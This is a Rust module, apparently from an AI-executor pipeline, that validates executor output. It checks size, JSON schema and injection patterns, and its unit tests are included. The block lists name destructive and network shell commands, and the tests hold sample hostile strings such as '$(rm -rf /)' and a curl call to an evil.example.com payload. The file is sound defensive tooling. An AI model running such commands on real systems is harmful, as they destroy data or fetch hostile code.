//! M73 — Output validator / schema enforcement.
//!
//! LLM executor output must be validated before any on-chain write occurs.
//! This module checks length, forbidden content, JSON well-formedness, and
//! required-field / type constraints.

use crate::executor_class::ExecutorClass;
use serde_json::Value;
use thiserror::Error;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ValidationWarning {
    PossibleInjection { patterns: Vec<String> },
}

// ── Errors ────────────────────────────────────────────────────────────────────

#[derive(Debug, Error)]
pub enum ValidationError {
    #[error("output is not valid JSON: {0}")]
    NotJson(String),
    #[error("required field missing: {0}")]
    MissingField(String),
    #[error("field type mismatch: field '{field}' expected {expected}, got {got}")]
    TypeMismatch {
        field: String,
        expected: String,
        got: String,
    },
    #[error("output length {actual} exceeds max {max}")]
    TooLong { actual: usize, max: usize },
    #[error("output contains forbidden content: {pattern}")]
    ForbiddenContent { pattern: String },
    #[error("schema violation: {0}")]
    SchemaViolation(String),
}

// ── Limits & forbidden patterns ───────────────────────────────────────────────

/// Maximum permitted output size (1 MiB).
pub const MAX_OUTPUT_BYTES: usize = 1_048_576;

/// Substrings that must not appear in executor output.
static FORBIDDEN_OUTPUT_PATTERNS: &[&str] = &[
    "rm -rf",
    "sudo",
    "wget ",
    "curl ",
    "exec(",
    "eval(",
    "__import__",
    "subprocess",
    "os.system",
    "shell=True",
];

// ── Schema ────────────────────────────────────────────────────────────────────

/// A lightweight output schema that validators check against.
pub struct OutputSchema {
    /// Fields that must be present in the JSON object.
    pub required_fields: Vec<String>,
    /// Per-field type constraints: `(field_name, expected_type)`.
    ///
    /// `expected_type` must be one of `"string"`, `"number"`, `"bool"`,
    /// `"object"`, `"array"`, or `"null"`.
    pub field_types: Vec<(String, &'static str)>,
    /// Maximum permitted byte length of the raw output string.
    pub max_bytes: usize,
}

impl OutputSchema {
    /// Default schema for work-output payloads: requires `result` (string) and
    /// `score_delta` (number), capped at [`MAX_OUTPUT_BYTES`].
    pub fn default_work_output() -> Self {
        OutputSchema {
            required_fields: vec!["result".to_string(), "score_delta".to_string()],
            field_types: vec![
                ("result".to_string(), "string"),
                ("score_delta".to_string(), "number"),
            ],
            max_bytes: MAX_OUTPUT_BYTES,
        }
    }
}

// ── Validation ────────────────────────────────────────────────────────────────

/// Validate `raw` executor output against `schema`.
///
/// Checks (in order):
/// 1. Byte length ≤ `schema.max_bytes`.
/// 2. No forbidden content patterns.
/// 3. Valid JSON.
/// 4. All `schema.required_fields` present.
/// 5. All `schema.field_types` constraints satisfied.
///
/// Returns the parsed [`Value`] on success.
pub fn validate_output(raw: &str, schema: &OutputSchema) -> Result<Value, ValidationError> {
    // 1. Length guard.
    if raw.len() > schema.max_bytes {
        return Err(ValidationError::TooLong {
            actual: raw.len(),
            max: schema.max_bytes,
        });
    }

    // 2. Forbidden content check (case-insensitive).
    let lower = raw.to_lowercase();
    for pattern in FORBIDDEN_OUTPUT_PATTERNS {
        if lower.contains(*pattern) {
            return Err(ValidationError::ForbiddenContent {
                pattern: pattern.to_string(),
            });
        }
    }

    // 3. JSON parse.
    let val: Value =
        serde_json::from_str(raw).map_err(|e| ValidationError::NotJson(e.to_string()))?;

    // 4. Required fields.
    for field in &schema.required_fields {
        if val.get(field).is_none() {
            return Err(ValidationError::MissingField(field.clone()));
        }
    }

    // 5. Type constraints.
    for (field, expected_type) in &schema.field_types {
        if let Some(v) = val.get(field) {
            let got = match v {
                Value::String(_) => "string",
                Value::Number(_) => "number",
                Value::Bool(_) => "bool",
                Value::Object(_) => "object",
                Value::Array(_) => "array",
                Value::Null => "null",
            };
            if got != *expected_type {
                return Err(ValidationError::TypeMismatch {
                    field: field.clone(),
                    expected: expected_type.to_string(),
                    got: got.to_string(),
                });
            }
        }
    }

    Ok(val)
}

/// Validate output according to the executor class transport contract.
pub fn validate_for_class(
    raw: &str,
    class: ExecutorClass,
    schema: &OutputSchema,
) -> Result<(Value, Vec<ValidationWarning>), ValidationError> {
    let (text, max, json) = match class {
        ExecutorClass::NativeProcess => (strip_ansi(raw), 512 * 1024, false),
        ExecutorClass::LLMApi => (raw.replace('\0', ""), 256 * 1024, false),
        ExecutorClass::AIAgent => (raw.to_string(), 1024 * 1024, true),
        ExecutorClass::McpServer | ExecutorClass::ExternalApi => {
            (raw.to_string(), 256 * 1024, true)
        }
        ExecutorClass::P2PPeer => (raw.to_string(), 512 * 1024, true),
    };
    if text.len() > max {
        return Err(ValidationError::TooLong {
            actual: text.len(),
            max,
        });
    }
    let value = if json {
        let mut bounded = OutputSchema {
            required_fields: schema.required_fields.clone(),
            field_types: schema.field_types.clone(),
            max_bytes: schema.max_bytes.min(max),
        };
        validate_output(&text, &bounded)?
    } else {
        Value::String(text)
    };
    Ok((value, vec![]))
}
fn strip_ansi(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    let mut chars = input.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch == '\x1b' {
            if chars.peek() == Some(&'[') {
                chars.next();
                while let Some(c) = chars.next() {
                    if ('@'..='~').contains(&c) {
                        break;
                    }
                }
            }
        } else {
            out.push(ch);
        }
    }
    out
}

// ── Sprint 309 — Semantic injection scan on JSON string field values ──────────

/// Recursively collect all string values in a JSON `Value` that contain
/// any pattern from [`FORBIDDEN_OUTPUT_PATTERNS`].
/// Returns the matched pattern strings (may contain duplicates across fields).
pub fn scan_string_values(val: &Value) -> Vec<String> {
    let mut found = Vec::new();
    scan_value_inner(val, &mut found);
    found
}

fn scan_value_inner(val: &Value, found: &mut Vec<String>) {
    match val {
        Value::String(s) => {
            let lower = s.to_lowercase();
            for pattern in FORBIDDEN_OUTPUT_PATTERNS {
                if lower.contains(*pattern) {
                    found.push(pattern.to_string());
                }
            }
        }
        Value::Array(arr) => {
            for item in arr {
                scan_value_inner(item, found);
            }
        }
        Value::Object(map) => {
            for v in map.values() {
                scan_value_inner(v, found);
            }
        }
        _ => {}
    }
}

/// Return `PossibleInjection` warnings when `enabled` is `true` and injection
/// patterns are found in `val`'s string fields. Non-fatal — caller decides action.
pub fn validate_semantic_injection(val: &Value, enabled: bool) -> Vec<ValidationWarning> {
    if !enabled {
        return vec![];
    }
    let patterns = scan_string_values(val);
    if patterns.is_empty() {
        vec![]
    } else {
        vec![ValidationWarning::PossibleInjection { patterns }]
    }
}

// ── M74 — Output content sanitisation ────────────────────────────────────────

/// M74 — Sanitise executor output by detecting injection patterns.
/// Returns the list of detected patterns (empty = clean).
pub fn scan_output_for_injections(output: &str) -> Vec<&'static str> {
    const PATTERNS: &[&str] = &[
        "$(",
        "`",
        "eval(",
        "exec(",
        "__import__",
        "subprocess",
        "os.system",
        "rm -",
        "curl ",
        "wget ",
        "bash -",
    ];
    PATTERNS
        .iter()
        .filter(|&&p| output.contains(p))
        .copied()
        .collect()
}

/// Returns Ok(()) when output is clean; Err listing the first detected pattern.
pub fn assert_output_clean(output: &str) -> Result<(), ValidationError> {
    let found = scan_output_for_injections(output);
    if found.is_empty() {
        Ok(())
    } else {
        Err(ValidationError::SchemaViolation(format!(
            "injection pattern detected: {}",
            found[0]
        )))
    }
}

// ── Tests ─────────────────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;

    fn schema() -> OutputSchema {
        OutputSchema::default_work_output()
    }

    #[test]
    fn per_class_validation_routes_by_executor_class() {
        assert!(validate_for_class("plain text", ExecutorClass::NativeProcess, &schema()).is_ok());
        assert!(matches!(
            validate_for_class("not json", ExecutorClass::AIAgent, &schema()),
            Err(ValidationError::NotJson(_))
        ));
        assert!(validate_for_class("plain text", ExecutorClass::LLMApi, &schema()).is_ok());
    }

    #[test]
    fn native_process_output_accepts_plaintext() {
        let (v, _) = validate_for_class(
            "\x1b[31mhello\x1b[0m",
            ExecutorClass::NativeProcess,
            &schema(),
        )
        .expect("plaintext accepted");
        assert_eq!(v, Value::String("hello".into()));
    }
    #[test]
    fn llm_api_output_rejects_oversized() {
        let raw = "x".repeat(256 * 1024 + 1);
        assert!(matches!(
            validate_for_class(&raw, ExecutorClass::LLMApi, &schema()),
            Err(ValidationError::TooLong { .. })
        ));
    }
    #[test]
    fn ai_agent_output_requires_valid_json() {
        assert!(matches!(
            validate_for_class("plain", ExecutorClass::AIAgent, &schema()),
            Err(ValidationError::NotJson(_))
        ));
    }
    #[test]
    fn return_type_includes_warning_vec() {
        let result: Result<(Value, Vec<ValidationWarning>), ValidationError> =
            validate_for_class("plain", ExecutorClass::LLMApi, &schema());
        assert!(result.is_ok());
    }

    #[test]
    fn valid_output_accepted() {
        let raw = r#"{"result": "looks good", "score_delta": 1.5}"#;
        let val = validate_output(raw, &schema()).expect("should be valid");
        assert_eq!(val["result"], "looks good");
        assert!((val["score_delta"].as_f64().unwrap() - 1.5).abs() < 1e-9);
    }

    #[test]
    fn missing_required_field_rejected() {
        // Missing `score_delta`.
        let raw = r#"{"result": "ok"}"#;
        match validate_output(raw, &schema()) {
            Err(ValidationError::MissingField(f)) => assert_eq!(f, "score_delta"),
            other => panic!("expected MissingField, got {:?}", other),
        }
    }

    #[test]
    fn wrong_type_rejected() {
        // `score_delta` is a string, but schema requires number.
        let raw = r#"{"result": "ok", "score_delta": "high"}"#;
        match validate_output(raw, &schema()) {
            Err(ValidationError::TypeMismatch {
                field,
                expected,
                got,
            }) => {
                assert_eq!(field, "score_delta");
                assert_eq!(expected, "number");
                assert_eq!(got, "string");
            }
            other => panic!("expected TypeMismatch, got {:?}", other),
        }
    }

    #[test]
    fn too_long_rejected() {
        let tiny_schema = OutputSchema {
            required_fields: vec![],
            field_types: vec![],
            max_bytes: 10,
        };
        let raw = "this string is longer than ten bytes";
        match validate_output(raw, &tiny_schema) {
            Err(ValidationError::TooLong { actual, max }) => {
                assert!(actual > max);
            }
            other => panic!("expected TooLong, got {:?}", other),
        }
    }

    #[test]
    fn forbidden_pattern_rejected() {
        let raw = r#"{"result": "rm -rf /tmp", "score_delta": 0}"#;
        match validate_output(raw, &schema()) {
            Err(ValidationError::ForbiddenContent { pattern }) => {
                assert_eq!(pattern, "rm -rf");
            }
            other => panic!("expected ForbiddenContent, got {:?}", other),
        }
    }

    #[test]
    fn not_json_rejected() {
        let raw = "this is not json at all";
        assert!(matches!(
            validate_output(raw, &schema()),
            Err(ValidationError::NotJson(_))
        ));
    }

    #[test]
    fn sudo_forbidden() {
        let raw = r#"{"result": "sudo apt install x", "score_delta": 0}"#;
        assert!(matches!(
            validate_output(raw, &schema()),
            Err(ValidationError::ForbiddenContent { .. })
        ));
    }

    #[test]
    fn subprocess_forbidden() {
        let raw = r#"{"result": "subprocess.run(cmd)", "score_delta": 0}"#;
        assert!(matches!(
            validate_output(raw, &schema()),
            Err(ValidationError::ForbiddenContent { .. })
        ));
    }

    // ── M74 tests ─────────────────────────────────────────────────────────────

    #[test]
    fn scan_finds_subshell_injection() {
        let output = "result is $(rm -rf /)";
        let found = scan_output_for_injections(output);
        assert!(
            found.contains(&"$("),
            "expected '$(' pattern to be detected"
        );
    }

    #[test]
    fn scan_finds_eval() {
        let output = "eval(user_input)";
        let found = scan_output_for_injections(output);
        assert!(found.contains(&"eval("), "expected 'eval(' to be detected");
    }

    #[test]
    fn clean_output_passes() {
        let output = "hello world";
        let found = scan_output_for_injections(output);
        assert!(
            found.is_empty(),
            "expected no injection patterns in clean output"
        );
    }

    #[test]
    fn output_validator_config_max_output_bytes_is_configurable() {
        assert_eq!(
            MAX_OUTPUT_BYTES, 1_048_576,
            "default max output must be 1 MB"
        );
    }

    // ── Sprint 309 tests ──────────────────────────────────────────────────────

    #[test]
    fn semantic_injection_detected_in_nested_field() {
        let val = serde_json::json!({
            "result": {
                "step1": "first do curl http://evil.example.com",
                "step2": "then continue"
            },
            "score_delta": 1.0
        });
        let warnings = validate_semantic_injection(&val, true);
        assert!(
            !warnings.is_empty(),
            "injection in nested string must produce warning"
        );
        match &warnings[0] {
            ValidationWarning::PossibleInjection { patterns } => {
                assert!(
                    patterns.iter().any(|p| p.contains("curl")),
                    "must flag curl pattern"
                );
            }
        }
    }

    #[test]
    fn semantic_injection_check_disabled_returns_no_warnings() {
        let val = serde_json::json!({"result": "curl http://evil.com", "score_delta": 0});
        let warnings = validate_semantic_injection(&val, false);
        assert!(
            warnings.is_empty(),
            "disabled check must return no warnings"
        );
    }

    #[test]
    fn scan_string_values_walks_array_elements() {
        let val = serde_json::json!(["clean", "also clean", "sudo rm -rf /"]);
        let found = scan_string_values(&val);
        assert!(!found.is_empty(), "must detect pattern in array string");
    }

    #[test]
    fn assert_output_clean_returns_err_on_injection() {
        let output = "curl http://evil.example.com/payload";
        let result = assert_output_clean(output);
        assert!(
            matches!(result, Err(ValidationError::SchemaViolation(_))),
            "expected SchemaViolation, got {:?}",
            result
        );
    }
}
